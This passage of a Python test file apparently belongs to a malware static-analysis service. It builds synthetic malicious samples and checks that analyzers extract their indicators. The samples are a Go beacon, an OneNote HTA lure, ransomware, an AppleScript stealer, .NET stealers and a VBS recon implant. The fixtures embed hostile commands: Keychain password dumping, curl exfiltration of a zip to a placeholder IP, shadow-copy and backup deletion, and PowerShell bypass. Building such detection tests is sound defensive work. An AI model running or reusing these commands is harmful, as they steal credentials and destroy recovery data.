        buf += _movz(len_reg, ln)
        cur_pc += 4
        return cur_pc

    def _emit_u64(buf: bytearray, cur_pc: int, rd: int, val: int) -> int:
        buf += _movz(rd, val & 0xFFFF, 0)
        cur_pc += 4
        for sh in (16, 32, 48):
            chunk = (val >> sh) & 0xFFFF
            if chunk:
                buf += _movk(rd, chunk, sh)
                cur_pc += 4
        return cur_pc

    user_funcs: list[tuple[str, int, int]] = []
    cursor = 0x100

    def _place(name: str, builder) -> None:
        nonlocal cursor
        f_off = cursor
        f_va = text_va + f_off
        code = builder(f_va)
        text[f_off : f_off + len(code)] = code
        user_funcs.append((name, f_off, len(code)))
        cursor = (f_off + len(code) + 15) & ~15

    # main.main: time.Sleep(3_000_000_000)
    def _b_main(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_u64(b, fva, 0, 3_000_000_000)
        b += _bl(pc, stub_va["time.Sleep"])
        b += _ret
        return bytes(b)

    # main.sleepObfuscated: time.Until + clamp 250_000_000 ns -> time.Sleep
    def _b_sleep(fva: int) -> bytes:
        b = bytearray()
        pc = fva
        b += _bl(pc, stub_va["time.Until"]); pc += 4
        pc = _emit_u64(b, pc, 1, 250_000_000)
        b += _bl(pc, stub_va["time.Sleep"])
        b += _ret
        return bytes(b)

    # main.enrollmentRetryDelay: cmp x1, #4003; b.ne +skip; mov x0, 120s; ret
    def _b_retry(fva: int) -> bytes:
        b = bytearray()
        pc = fva
        b += _cmp_imm(1, 4003); pc += 4
        b += _b_cond(pc, pc + 20, 1); pc += 4  # b.ne -> ret
        pc = _emit_u64(b, pc, 0, 120_000_000_000)
        b += _ret; pc += 4
        b += _ret
        return bytes(b)

    # main.runClient: fmt.Sprintf("%s/api/v2/%s/ws") + convT64(4194305) -> atomic.Value.Store
    def _b_rc(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_str(b, fva, 0, 1, p_ws, l_ws)
        b += _bl(pc, stub_va["fmt.Sprintf"]); pc += 4
        pc = _emit_u64(b, pc, 0, 4194305)
        b += _bl(pc, stub_va["runtime.convT64"]); pc += 4
        b += _bl(pc, stub_va["sync/atomic.(*Value).Store"]); pc += 4
        b += _ret
        return bytes(b)

    # main.buildDialOptions: CanonicalMIMEHeaderKey("x-custom-auth") + "msgpack"
    def _b_bd(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_str(b, fva, 0, 1, p_hdr, l_hdr)
        b += _bl(pc, stub_va["net/textproto.CanonicalMIMEHeaderKey"]); pc += 4
        pc = _emit_str(b, pc, 1, 2, p_sub, l_sub)
        b += _ret
        return bytes(b)

    # acme-agent/cmd/agent/config.Load: os.ReadFile("cfg/beacon.json") + os.Getenv("ACME_TLS_INSECURE_SKIP_VERIFY")
    def _b_cfg(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_str(b, fva, 0, 1, p_cfg, l_cfg)
        b += _bl(pc, stub_va["os.ReadFile"]); pc += 4
        pc = _emit_str(b, pc, 0, 1, p_env, l_env)
        b += _bl(pc, stub_va["os.Getenv"]); pc += 4
        b += _ret
        return bytes(b)

    # acme-agent/cmd/agent/config.platformMachineID: ioreg + IOPlatformExpertDevice + IOPlatformSerialNumber
    def _b_hw(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_str(b, fva, 0, 1, p_ioreg, l_ioreg)
        pc = _emit_str(b, pc, 2, 3, p_cls, l_cls)
        pc = _emit_str(b, pc, 4, 5, p_prop, l_prop)
        b += _bl(pc, stub_va["os/exec.Command"]); pc += 4
        b += _ret
        return bytes(b)

    # acme-agent/cmd/agent/mutex.Acquire: fmt.Sprintf("acme-%s.lock") + unix.Flock
    def _b_mx(fva: int) -> bytes:
        b = bytearray()
        pc = _emit_str(b, fva, 0, 1, p_lock, l_lock)
        b += _bl(pc, stub_va["fmt.Sprintf"]); pc += 4
        b += _bl(pc, stub_va["golang.org/x/sys/unix.Flock"]); pc += 4
        b += _ret
        return bytes(b)

    _place("main.main", _b_main)
    _place("main.sleepObfuscated", _b_sleep)
    _place("main.enrollmentRetryDelay", _b_retry)
    _place("main.runClient", _b_rc)
    _place("main.buildDialOptions", _b_bd)
    _place("acme-agent/cmd/agent/config.Load", _b_cfg)
    _place("acme-agent/cmd/agent/config.platformMachineID", _b_hw)
    _place("acme-agent/cmd/agent/mutex.Acquire", _b_mx)

    all_entries = [(name, off) for name, off in stubs] + [(name, off) for name, off, _sz in user_funcs]
    all_entries.sort(key=lambda x: x[1])

    # Build valid Go 1.20+ __gopclntab
    funcnames = bytearray(b"\x00")
    name_offsets = []
    for name, _off in all_entries:
        name_offsets.append(len(funcnames))
        funcnames.extend(name.encode("utf-8") + b"\x00")
    filetab = b"acme-agent/cmd/agent/config/config.go\x00acme-agent/cmd/agent/mutex/mutex.go\x00"

    funcname_off = 0x50
    filetab_off = (funcname_off + len(funcnames) + 7) & ~7
    pctab_off = (filetab_off + len(filetab) + 7) & ~7
    pcln_off = pctab_off + 8
    nfunc = len(all_entries)
    ftab_size = (nfunc + 1) * 8

    pc_buf = bytearray(pcln_off + ftab_size + nfunc * 16)
    pc_buf[0:8] = b"\xf1\xff\xff\xff\x00\x00\x04\x08"
    struct.pack_into(
        "<8Q", pc_buf, 8,
        nfunc, 2, text_va, funcname_off, 0, filetab_off, pctab_off, pcln_off,
    )
    pc_buf[funcname_off : funcname_off + len(funcnames)] = funcnames
    pc_buf[filetab_off : filetab_off + len(filetab)] = filetab
    for i, (_name, eoff) in enumerate(all_entries):
        fioff = ftab_size + i * 16
        struct.pack_into("<II", pc_buf, pcln_off + i * 8, eoff, fioff)
        struct.pack_into("<Ii", pc_buf, pcln_off + fioff, eoff, name_offsets[i])
    struct.pack_into("<II", pc_buf, pcln_off + nfunc * 8, 0x1000, 0)

    # Assemble minimal ARM64 Mach-O64 file
    def _sect(name: bytes, seg: bytes, addr: int, sz: int, off: int) -> bytes:
        return struct.pack(
            "<16s16sQQIIIIIIII",
            name.ljust(16, b"\x00"), seg.ljust(16, b"\x00"),
            addr, sz, off, 0, 0, 0, 0, 0, 0, 0,
        )

    seg1_sz = 72 + 2 * 80
    seg2_sz = 72 + 1 * 80
    total_cmds = seg1_sz + seg2_sz
    hdr = struct.pack("<IIIIIIII", 0xFEEDFACF, 0x0100000C, 0, 2, 2, total_cmds, 0, 0)
    seg_text = (
        struct.pack("<II16sQQQQIIII", 0x19, seg1_sz, b"__TEXT".ljust(16, b"\x00"), base, 0x3000, 0, 0x3000, 7, 5, 2, 0)
        + _sect(b"__text", b"__TEXT", text_va, 0x1000, 0x1000)
        + _sect(b"__rodata", b"__TEXT", ro_va, len(ro), 0x2000)
    )
    seg_dc = (
        struct.pack("<II16sQQQQIIII", 0x19, seg2_sz, b"__DATA_CONST".ljust(16, b"\x00"), pcln_va, len(pc_buf), 0x3000, len(pc_buf), 3, 3, 1, 0)
        + _sect(b"__gopclntab", b"__DATA_CONST", pcln_va, len(pc_buf), 0x3000)
    )

    macho = bytearray(0x3000 + len(pc_buf))
    macho[0 : len(hdr)] = hdr
    macho[len(hdr) : len(hdr) + len(seg_text)] = seg_text
    macho[len(hdr) + len(seg_text) : len(hdr) + len(seg_text) + len(seg_dc)] = seg_dc
    macho[0x1000 : 0x2000] = text
    macho[0x2000 : 0x2000 + len(ro)] = ro
    macho[0x3000 : 0x3000 + len(pc_buf)] = pc_buf

    rep = run_quickscan(bytes(macho), "beacon_arm64", extract_children=False)
    assert rep["verdict"] == "malicious"
    gm = rep["static_metadata"]["go_macho"]
    assert gm["architecture"] == "arm64"
    assert gm["root_module"] == "acme-agent"
    assert gm["supervisor_sleep_ns"] == 3_000_000_000
    assert gm["anti_sandbox_sleep"]["chunk_cap_ns"] == 250_000_000
    assert gm["websocket_c2"]["url_format"] == "%s/api/v2/%s/ws"
    assert gm["websocket_c2"]["read_limit_bytes"] == 4194305
    assert gm["websocket_c2"]["subprotocols"] == ["msgpack"]
    assert gm["websocket_c2"]["http_headers"] == [{"raw": "x-custom-auth", "canonical": "X-Custom-Auth"}]
    assert gm["websocket_c2"]["close_code_delays"]["4003"]["seconds"] == 120
    assert gm["config_paths"] == ["cfg/beacon.json"]
    assert gm["tls_skip_verify_env"] == "ACME_TLS_INSECURE_SKIP_VERIFY"
    assert gm["host_fingerprinting"]["iokit_property"] == "IOPlatformSerialNumber"
    assert gm["single_instance_lock"]["lockfile_pattern"] == "acme-%s.lock"
    assert gm["launch_agent_plists"][0]["label"] == "com.acme.beacon"


def test_onenote_embedded_hta_and_obfuscation():
    """Verify MS-ONESTORE OneNote embedded HTA extraction, delimiter deobfuscation, and metadata."""
    import struct
    from app.services.analyzers.msg_onenote_analyzer import ONENOTE_FDS_GUID, ONENOTE_SECTION_GUID

    hta = (
        '<html><div id="content">v9X9a9X9r9X9 x9X9=9X9 19X9;</div>'
        '<script>var h1 = "deadbeef0123456789abcdef01234567";'
        'var s = document.getElementById("content").innerText.replace(new RegExp("9X9", "g"), "");'
        'var sh = new ActiveXObject("WScript.Shell");'
        'sh.RegWrite("HKCU\\\\Software\\\\Demo\\\\Stage", "http://198.51.100.77/stage.dat");'
        '</script></html>'
    ).encode("utf-8")
    fds = ONENOTE_FDS_GUID + struct.pack("<Q", len(hta)) + b"\x00" * 12 + hta
    meta_u16 = "lure.hta".encode("utf-16le") + b"\x00\x00" + r"D:\builder\one\lure.hta".encode("utf-16le") + b"\x00\x00"
    one_blob = ONENOTE_SECTION_GUID + b"\x00" * 32 + meta_u16 + fds

    rep = run_quickscan(one_blob, "invoice.one", extract_children=False)
    assert rep["file_type"] == "Microsoft OneNote Section (.one)"
    assert rep["verdict"] == "malicious"
    one = rep["static_metadata"]["onenote_analysis"]
    assert one["lured_attachments"] == ["lure.hta"]
    assert one["lured_extensions"] == ["hta"]
    assert one["source_file_paths"] == [r"D:\builder\one\lure.hta"]
    assert one["embedded_urls"] == ["http://198.51.100.77/stage.dat"]
    assert one["registry_keys"] == [r"HKCU\Software\Demo\Stage"]
    assert one["h1_values"] == ["deadbeef0123456789abcdef01234567"]


def test_pe32_ransomware_behavioral_disassembly():
    """Verify generic PE32 ransomware behavioral disassembly (recovery inhibition, IFEO keys, emails/onion)."""
    from app.services.analyzers.pe_ransomware_config import analyze_pe_ransomware_and_dropper

    blob = (
        b"MZ" + b"\x00" * 126
        + "/c bcdedit /set {current} bootstatuspolicy ignoreallfailures\x00".encode("utf-16le")
        + "/c bcdedit /set {current} recoveryenabled no\x00".encode("utf-16le")
        + "vssadmin.exe delete shadows /all /quiet\x00".encode("utf-16le")
        + b"Contact: demo.locker@onionmail.org\n"
        + b"Site: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.onion\n"
    )
    meta, inds, iocs = analyze_pe_ransomware_and_dropper(blob, "locker.exe")
    assert meta is not None
    assert "vssadmin.exe delete shadows /all /quiet" in meta["recovery_inhibition_commands"]
    assert "bcdedit /set {current} bootstatuspolicy ignoreallfailures" in meta["recovery_inhibition_commands"]
    assert "bcdedit /set {current} recoveryenabled no" in meta["recovery_inhibition_commands"]
    assert meta["threat_actor_emails"] == ["demo.locker@onionmail.org"]
    assert meta["tor_onion_domains"] == ["aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.onion"]
    assert "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.onion" in iocs["domains"]
    assert any(i["mitre_technique"] == "T1490" for i in inds)


def test_macho64_hex_applescript_stealer():
    """Verify Mach-O64 hex-encoded AppleScript stealer decoding and handler/Keychain extraction."""
    import struct

    script = (
        'on GetUUID(p, s)\n'
        '  set uuid to text uStart thru (uStart + 31) of fileContents\n'
        '  return uuid\n'
        'end GetUUID\n'
        'on GrabFolderLimit(src, dst)\n'
        '  if bankSize < 25 * 1024 * 1024 then\n'
        '    return true\n'
        '  end if\n'
        'end GrabFolderLimit\n'
        'on firewallets(fp, wm)\n'
        '  set u to GetUUID(fp & "/user.js", "wallet")\n'
        'end firewallets\n'
        'on parseFirefox(ff, wm)\n'
        '  set f to "cookies.sqlite"\n'
        '  firewallets(ff, wm)\n'
        'end parseFirefox\n'
        'on grabChromium(wm, chromium_map)\n'
        '  set p to "Local Extension Settings"\n'
        'end grabChromium\n'
        'set pw to do shell script "security 2>&1 > /dev/null find-generic-password -ga \\"Chrome\\" | awk \\"{print $2}\\""\n'
        'do shell script "curl -X POST --data-binary @/tmp/ex.zip http://198.51.100.42/gate"\n'
    )
    hex_blob = script.encode("utf-8").hex().encode("ascii") + b"\x00_system\x00"
    seg_cmd_size = 72 + 80
    cstr_off = 0x200
    macho = bytearray(cstr_off + len(hex_blob))
    struct.pack_into("<IIIIIIII", macho, 0, 0xFEEDFACF, 0x01000007, 3, 2, 1, seg_cmd_size, 0, 0)
    struct.pack_into(
        "<II16sQQQQIIII", macho, 32,
        0x19, seg_cmd_size, b"__TEXT".ljust(16, b"\x00"),
        0x100000000, len(macho), 0, len(macho), 7, 5, 1, 0,
    )
    struct.pack_into(
        "<16s16sQQIIIIIIII", macho, 104,
        b"__cstring".ljust(16, b"\x00"), b"__TEXT".ljust(16, b"\x00"),
        0x100000000 + cstr_off, len(hex_blob), cstr_off, 0, 0, 0, 0, 0, 0, 0,
    )
    macho[cstr_off : cstr_off + len(hex_blob)] = hex_blob

    rep = run_quickscan(bytes(macho), "stealer_macho", extract_children=False)
    assert rep["verdict"] == "malicious"
    hp = rep["static_metadata"]["macos_macho"]["hex_applescript_payload"]
    assert hp["hex_blob_short_va"] == "0x200"
    assert hp["execution_syscall"] == "system"
    asa = hp["applescript_analysis"]
    assert asa["uuid_extract_length"] == 32
    assert asa["grab_folder_size_limit_str"] == "25 MB"
    assert asa["firefox_wallet_pref_file"] == "user.js"
    assert asa["firefox_collector_function"] == "parseFirefox"
    assert asa["chromium_collector_function"] == "grabChromium"
    assert asa["keychain_password_commands"] == [
        'security 2>&1 > /dev/null find-generic-password -ga "Chrome" | awk "{print $2}"'
    ]
    assert asa["exfil_ips"] == ["198.51.100.42"]


def test_dotnet_cil_tripledes_string_decryption():
    """Verify generic ECMA-335 CIL TripleDES-ECB MD5 string decryptor & resilient #US reader."""
    import base64
    import hashlib
    import struct
    from types import SimpleNamespace
    from Crypto.Cipher import DES3
    from Crypto.Util.Padding import pad
    from app.services.analyzers.dotnet_stealer_il import _decrypt_dotnet_crypto_strings

    passphrase = "SyntheticTestKey123!"
    h = hashlib.md5(passphrase.encode("utf-8")).digest()
    key24 = h + h[:8]

    def _enc(pt: str) -> str:
        ct = DES3.new(key24, DES3.MODE_ECB).encrypt(pad(pt.encode("utf-8"), 8))
        return base64.b64encode(ct).decode("ascii")

    enc_c2 = _enc("http://203.0.113.55:9090")
    enc_ext = _enc("chromeProfileData")

    # Build raw #US stream (deliberately omitting trailing flag on first entry to test resilience)
    def _us_entry(s: str, omit_flag: bool = False) -> bytes:
        u16 = s.encode("utf-16le")
        body = u16 if omit_flag else (u16 + b"\x00")
        ln = len(body)
        hdr = bytes([ln]) if ln < 0x80 else struct.pack(">H", 0x8000 | ln)
        return hdr + body

    raw_us = b"\x00"
    off_key = len(raw_us)
    raw_us += _us_entry(passphrase, omit_flag=True)
    raw_us += _us_entry(enc_c2)
    raw_us += _us_entry(enc_ext)

    # Synthetic CIL body calling FromBase64String + MD5 + TripleDES + set_Mode(2=ECB) + set_Padding(2=PKCS7)
    il = (
        b"\x28" + struct.pack("<I", 0x0A000001)  # Convert.FromBase64String
        + b"\x73" + struct.pack("<I", 0x0A000002)  # MD5CryptoServiceProvider..ctor
        + b"\x72" + struct.pack("<I", 0x70000000 | off_key)  # ldstr passphrase
        + b"\x73" + struct.pack("<I", 0x0A000003)  # TripleDESCryptoServiceProvider..ctor
        + b"\x18"  # ldc.i4.2 (CipherMode.ECB)
        + b"\x6f" + struct.pack("<I", 0x0A000004)  # SymmetricAlgorithm.set_Mode
        + b"\x18"  # ldc.i4.2 (PaddingMode.PKCS7)
        + b"\x6f" + struct.pack("<I", 0x0A000005)  # SymmetricAlgorithm.set_Padding
        + b"\x2a"  # ret
    )
    fake_data = bytes([((len(il) << 2) | 2)]) + il  # Tiny CIL method header at offset 0

    def _mref(cls_name: str, name: str):
        return SimpleNamespace(Name=name, Class=SimpleNamespace(row=SimpleNamespace(TypeName=cls_name)))

    mrefs = [
        _mref("Convert", "FromBase64String"),
        _mref("MD5CryptoServiceProvider", ".ctor"),
        _mref("TripleDESCryptoServiceProvider", ".ctor"),
        _mref("SymmetricAlgorithm", "set_Mode"),
        _mref("SymmetricAlgorithm", "set_Padding"),
    ]
    fake_dn = SimpleNamespace(
        get_offset_from_rva=lambda rva: 0,
        net=SimpleNamespace(
            user_strings=SimpleNamespace(sizeof=lambda: len(raw_us), get_data_at_offset=lambda o, n: raw_us[o : o + n]),
            mdtables=SimpleNamespace(
                MemberRef=SimpleNamespace(rows=mrefs),
                MethodDef=SimpleNamespace(rows=[SimpleNamespace(Name="DecryptStr", Rva=0x2050)]),
            ),
        ),
    )

    res = _decrypt_dotnet_crypto_strings(fake_dn, fake_data)
    assert res is not None
    assert res["decryptor_method"] == "DecryptStr"
    assert res["algorithm"] == "TripleDES"
    assert res["cipher_mode"] == "ECB"
    assert res["key_derivation"] == "MD5"
    assert res["decrypted_c2_urls"] == ["http://203.0.113.55:9090"]
    assert res["decrypted_c2_ports"] == [9090]
    assert res["decrypted_strings"][enc_ext] == "chromeProfileData"


def test_pe_native_backdoor_dynamic_api_and_p2p_service_dll() -> None:
    """Verify x86 dynamic API table resolver (with interleaved pushes) and comparison-chain/P2P helpers."""
    import capstone
    from types import SimpleNamespace
    from app.services.analyzers.pe_native_backdoor import _resolve_dynamic_api_table_x86

    # Synthetic PE-like string map at image base 0x10000000
    ib = 0x10000000
    # Build raw buffer containing null-terminated strings at known RVAs
    buf = bytearray(0x400)
    def put_str(rva: int, s: str) -> int:
        b = s.encode("ascii") + b"\x00"
        buf[rva : rva + len(b)] = b
        return ib + rva

    va_advapi = put_str(0x100, "Advapi32.dll")
    va_gpa = put_str(0x120, "GetProcAddress")
    va_open = put_str(0x140, "OpenSCManagerA")
    va_create = put_str(0x160, "CreateServiceA")

    fake_pe = SimpleNamespace(
        OPTIONAL_HEADER=SimpleNamespace(ImageBase=ib),
        get_offset_from_rva=lambda rva: rva if 0 <= rva < len(buf) else None,
    )
    iat = {0x10008000: "LoadLibraryA", 0x10008004: "GetProcAddress"}
    # Assemble MSVC-style interleaved dynamic resolver:
    # push va_advapi; call [LoadLibraryA]; mov esi, eax;
    # push va_gpa; push esi; call [GetProcAddress]; mov [0x1000d000], eax;
    # push va_open; push esi; call [0x1000d000];
    # push va_create; push esi; mov [0x1000d004], eax; call [0x1000d000];
    # mov [0x1000d008], eax; ret
    code = (
        b"\x68" + struct.pack("<I", va_advapi)
        + b"\xff\x15" + struct.pack("<I", 0x10008000)
        + b"\x89\xc6"
        + b"\x68" + struct.pack("<I", va_gpa)
        + b"\x56"
        + b"\xff\x15" + struct.pack("<I", 0x10008004)
        + b"\xa3" + struct.pack("<I", 0x1000D000)
        + b"\x68" + struct.pack("<I", va_open)
        + b"\x56"
        + b"\xff\x15" + struct.pack("<I", 0x1000D000)
        + b"\x68" + struct.pack("<I", va_create)
        + b"\x56"
        + b"\xa3" + struct.pack("<I", 0x1000D004)
        + b"\xff\x15" + struct.pack("<I", 0x1000D000)
        + b"\xa3" + struct.pack("<I", 0x1000D008)
        + b"\xc3"
    )
    md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_32)
    insns = list(md.disasm(code, 0x10001000))
    dyn_iat, by_dll = _resolve_dynamic_api_table_x86({0x10001000: insns}, fake_pe, bytes(buf), iat, {})
    assert dyn_iat[0x1000D000] == "GetProcAddress"
    assert dyn_iat[0x1000D004] == "OpenSCManagerA"
    assert dyn_iat[0x1000D008] == "CreateServiceA"
    assert "Advapi32.dll" in by_dll
    assert "OpenSCManagerA" in by_dll["Advapi32.dll"]
    assert "CreateServiceA" in by_dll["Advapi32.dll"]


def test_go_pe32_ransomware_stack_abi_and_ps_decoder() -> None:
    """Verify Go PE32 x86 stack-ABI tracer and UTF-16LE Base64 PowerShell command decoder."""
    import base64
    from app.services.analyzers.go_pe_analyzer import _analyze_go_pe32_main_funcs, _decode_powershell_b64

    ps_plain = "while($true){ Stop-Process -Name monitor -Force; Start-Sleep 2 }"
    b64_ps = base64.b64encode(ps_plain.encode("utf-16le")).decode("ascii")
    raw_cmd = f'powershell.exe -ep bypass -e {b64_ps}'
    assert _decode_powershell_b64(raw_cmd) == ps_plain

    # Build synthetic memory-mapped image with .rdata strings and .data Go string struct
    base = 0x400000
    rva_td = 0x401000
    rva_rd = 0x410000
    rva_dd = 0x420000
    img = bytearray(0x25000)

    def put_rd(off: int, s: str) -> tuple[int, int]:
        b = s.encode("ascii")
        img[0x10000 + off : 0x10000 + off + len(b)] = b
        return rva_rd + off, len(b)

    p_cmd, l_cmd = put_rd(0x000, raw_cmd)
    p_dev, l_dev = put_rd(0x400, "\\\\.\\PHYSICALDRIVE0")
    p_rec, l_rec = put_rd(0x440, "wbadmin DELETE SYSTEMSTATEBACKUP")
    p_note, l_note = put_rd(0x480, "README_RESTORE.txt")
    # Global Go string struct in .data at 0x420010 -> (p_note, l_note)
    struct.pack_into("<II", img, 0x20010, p_note, l_note)

    # Assemble 3 synthetic Go PE32 functions in .text (starting at 0x401000):
    # fn1 @ 0x401000: lea eax,[p_cmd]; mov [esp],eax; mov dword ptr [esp+4],l_cmd; call 0x401200 (main.ExecuteCommand); ret
    # fn2 @ 0x401040: lea eax,[p_dev]; mov [esp],eax; mov dword ptr [esp+4],l_dev; call 0x401220 (os.OpenFile); ret
    # fn3 @ 0x401080: lea eax,[p_rec]; mov [esp],eax; mov dword ptr [esp+4],l_rec; call 0x401200; mov ebp,[0x420010]; call 0x401240 (os.WriteFile); ret
    td = bytearray(0x300)

    def emit_call_str(fn_off: int, str_va: int, str_len: int, call_va: int, extra: bytes = b"") -> int:
        cur = fn_off
        code = (
            b"\x8d\x05" + struct.pack("<I", str_va)  # lea eax, [str_va]
            + b"\x89\x04\x24"                         # mov [esp], eax
            + b"\xc7\x44\x24\x04" + struct.pack("<I", str_len)  # mov dword ptr [esp+4], str_len
        )
        call_addr = rva_td + cur + len(code)
        rel = call_va - (call_addr + 5)
        code += b"\xe8" + struct.pack("<i", rel) + extra + b"\xc3"
        td[cur : cur + len(code)] = code
        return len(code)

    sz1 = emit_call_str(0x00, p_cmd, l_cmd, 0x401200)
    sz2 = emit_call_str(0x40, p_dev, l_dev, 0x401220)
    # Extra for fn3: mov ebp, dword ptr [0x420010]; call 0x401240
    # Compute call offset after the initial emit (6 + 3 + 8 + 5 = 22 bytes before extra)
    extra_start = rva_td + 0x80 + 22
    extra_fn3 = b"\x8b\x2d" + struct.pack("<I", 0x420010)
    rel_wf = 0x401240 - (extra_start + len(extra_fn3) + 5)
    extra_fn3 += b"\xe8" + struct.pack("<i", rel_wf)
    sz3 = emit_call_str(0x80, p_rec, l_rec, 0x401200, extra=extra_fn3)

    addr2name = {
        0x401200: "main.ExecuteCommand",
        0x401220: "os.OpenFile",
        0x401240: "os.WriteFile",
    }
    main_funcs = [
        ("main.KillLoop", 0x401000, sz1),
        ("main.CheckAdmin", 0x401040, sz2),
        ("main.WipeAndNote", 0x401080, sz3),
    ]
    out = _analyze_go_pe32_main_funcs(
        main_funcs, addr2name, bytes(td), rva_td, bytes(img), base, rva_rd, rva_rd + 0x1000, rva_dd, rva_dd + 0x1000
    )
    assert out["decoded_powershell_commands"] == [ps_plain]
    assert out["admin_privilege_checks"][0]["target"] == "\\\\.\\PHYSICALDRIVE0"
    assert out["recovery_inhibition_commands"][0]["command"] == "wbadmin DELETE SYSTEMSTATEBACKUP"
    assert out["ransom_note_filenames"][0]["filename"] == "README_RESTORE.txt"


def test_vba_script_apt_recon_stdregprov_and_exfil() -> None:
    """Verify VBS analyzer extracts per-procedure WMI recon, StdRegProv tampering, multipart exfil, Shell & Word COM."""
    vbs = b'''
Function HostRecon()
  Set w = GetObject("winmgmts:")
  For Each c in w.InstancesOf("Win32_ComputerSystem")
    s = "Host: " & c.Caption & "Model: " & c.Model
  Next
End Function

Function ListAv()
  Set w = GetObject("winmgmts:\\root\\SecurityCenter2")
  Set av = w.InstancesOf("AntiVirusProduct")
End Function

Function ListProcs()
  Set w = GetObject("winmgmts:\\root\\cimv2")
  Set ps = w.ExecQuery("Select * from Win32_Process")
End Function

Sub Upload(d)
  hdr = "Content-Disposition: form-data; name=""f""; filename=""report.txt"""
  With CreateObject("Microsoft.XMLHTTP")
    .Open "POST", "http://c2.example.test/upload.php", False
  End With
End Sub

Sub TweakReg()
  Const hk = &H80000001
  p = "Software\\Vendor\\App"
  With GetObject("winmgmts:\\root\\default:StdRegProv")
    .SetStringValue hk, p, "Telemetry", "no"
  End With
End Sub

Function DirEnum()
  Set sh = CreateObject("Shell.Application").Namespace(5)
  r = sh.Self.Path
End Function

Function DocHist()
  Set wd = CreateObject("Word.Application")
  For Each f in wd.RecentFiles
  Next
End Function
'''
    rep = run_quickscan(vbs, "recon_implant.vbs", extract_children=False)
    assert rep["verdict"] == "malicious"
    vs = rep["static_metadata"]["vba_script"]
    procs = {p["name"]: p for p in vs["procedures"]}
    assert procs["HostRecon"]["collected_info_count"] == 2
    assert procs["ListAv"]["wmi_classes"] == ["AntiVirusProduct"]
    assert procs["ListProcs"]["wmi_classes"] == ["Win32_Process"]
    assert procs["Upload"]["exfil_filenames"] == ["report.txt"]
    assert procs["TweakReg"]["registry_modifications"][0]["full_path"] == "HKCU\\Software\\Vendor\\App\\Telemetry"
    assert procs["DirEnum"]["shell_namespace_ops"][0]["root_path_expression"] == "sh.Self.Path"
    assert procs["DocHist"]["office_com_collections"][0]["collection_property"] == "wd.RecentFiles"
    assert vs["domains"] == ["c2.example.test"]


def test_dotnet_cctor_base64_field_encoding_tracking() -> None:
    """Verify `.cctor` CIL field extractor tracks Base64-encoded fields across FromBase64String + GetString."""
    import base64
    from types import SimpleNamespace
    from app.services.analyzers.dotnet_stealer_il import _extract_cctor_string_fields

    raw_b64 = base64.b64encode(b"SECRET_KEY_12345").decode("ascii")
    us_map = {1: raw_b64, 2: "my_mutex"}
    fake_us = SimpleNamespace(get=lambda idx: SimpleNamespace(value=us_map[idx]) if idx in us_map else None)
    fdefs = {0x04000001: "Config::XORKey", 0x04000002: "Config::Mutex"}
    mrefs = {0x0A000001: "FromBase64String", 0x0A000002: "GetString"}

    # ldstr(1); call FromBase64String; callvirt GetString; stsfld XORKey; ldstr(2); stsfld Mutex; ret
    il = (
        b"\x72" + struct.pack("<I", 0x70000001)
        + b"\x28" + struct.pack("<I", 0x0A000001)
        + b"\x6f" + struct.pack("<I", 0x0A000002)
        + b"\x80" + struct.pack("<I", 0x04000001)
        + b"\x72" + struct.pack("<I", 0x70000002)
        + b"\x80" + struct.pack("<I", 0x04000002)
        + b"\x2a"
    )
    encs: dict[str, str] = {}
    out = _extract_cctor_string_fields(il, fake_us, fdefs, {}, mrefs, encodings_out=encs)
    assert out["XORKey"] == raw_b64
    assert out["Mutex"] == "my_mutex"
    assert encs["XORKey"] == "Base64"
    assert "Mutex" not in encs


def test_dotnet_reactor_unpacker_and_cil_emulator() -> None:
    """Verify .NET ResourceSet PE decompression and pure-Python CIL emulator for .NET Reactor strings."""
    import gzip
    from app.services.analyzers.dotnet_reactor_unpacker import (
        _emulate_reactor_string_decryptor,
        _parse_reactor_utf16_table,
        _try_decompress_pe,
    )

    # 1. Verify 4-byte-length-prefixed GZip PE decompression (`[len32][1f 8b 08 ...]`)
    fake_pe = bytearray(0x200)
    fake_pe[0:2] = b"MZ"
    struct.pack_into("<I", fake_pe, 0x3C, 0x80)
    fake_pe[0x80:0x84] = b"PE\x00\x00"
    gz = gzip.compress(bytes(fake_pe))
    prefixed = struct.pack("<I", len(gz)) + gz
    out_pe, fmt = _try_decompress_pe(prefixed)
    assert out_pe == bytes(fake_pe)
    assert fmt == "len32_gzip"

    # 2. Build a synthetic UTF-16LE `.NET Reactor` string table XOR-encrypted with 0x5A
    def encode_entry(s: str) -> bytes:
        u = s.encode("utf-16le")
        return struct.pack("<I", len(u)) + u

    plain_tbl = b"".join(
        encode_entry(s)
        for s in (
            "GetCOOKIESreg",
            "Software\\Martin Prikryl\\WinSCP 2\\Sessions",
            "Software\\FTPware\\CoreFTP\\Sites",
            "Accounts.tdat",
            "Application: Foxmail",
        )
    )
    assert len(_parse_reactor_utf16_table(plain_tbl)) == 5
    enc_tbl = bytes(b ^ 0x5A for b in plain_tbl)

    # Assemble minimal CIL method:
    # loc0 = ReadBytes(null, len); for (loc1=0; loc1 < loc0.Length; loc1++) loc0[loc1] ^= 0x5A; ToInt32(loc0, 0); ret
    il = bytearray()
    il += b"\x14\x14\x28" + struct.pack("<I", 0x0A000001)  # call ReadBytes -> loc0
    il += b"\x0a"                                          # stloc.0
    il += b"\x16\x0b"                                      # ldc.i4.0; stloc.1 (i=0)
    loop_hdr = len(il)
    il += b"\x07\x06\x8e\x69"                              # ldloc.1; ldloc.0; ldlen; conv.i4
    bge_pos = len(il)
    il += b"\x3c\x00\x00\x00\x00"                          # bge loop_end (patched below)
    il += b"\x06\x07\x06\x07\x91"                          # ldloc.0; ldloc.1; ldloc.0; ldloc.1; ldelem.u1
    il += b"\x1f\x5a\x61\xd2\x9c"                          # ldc.i4.s 0x5A; xor; conv.u1; stelem.i1
    il += b"\x07\x17\x58\x0b"                              # ldloc.1; ldc.i4.1; add; stloc.1
    br_back_pos = len(il)
    il += b"\x38" + struct.pack("<i", loop_hdr - (br_back_pos + 5))
    loop_end = len(il)
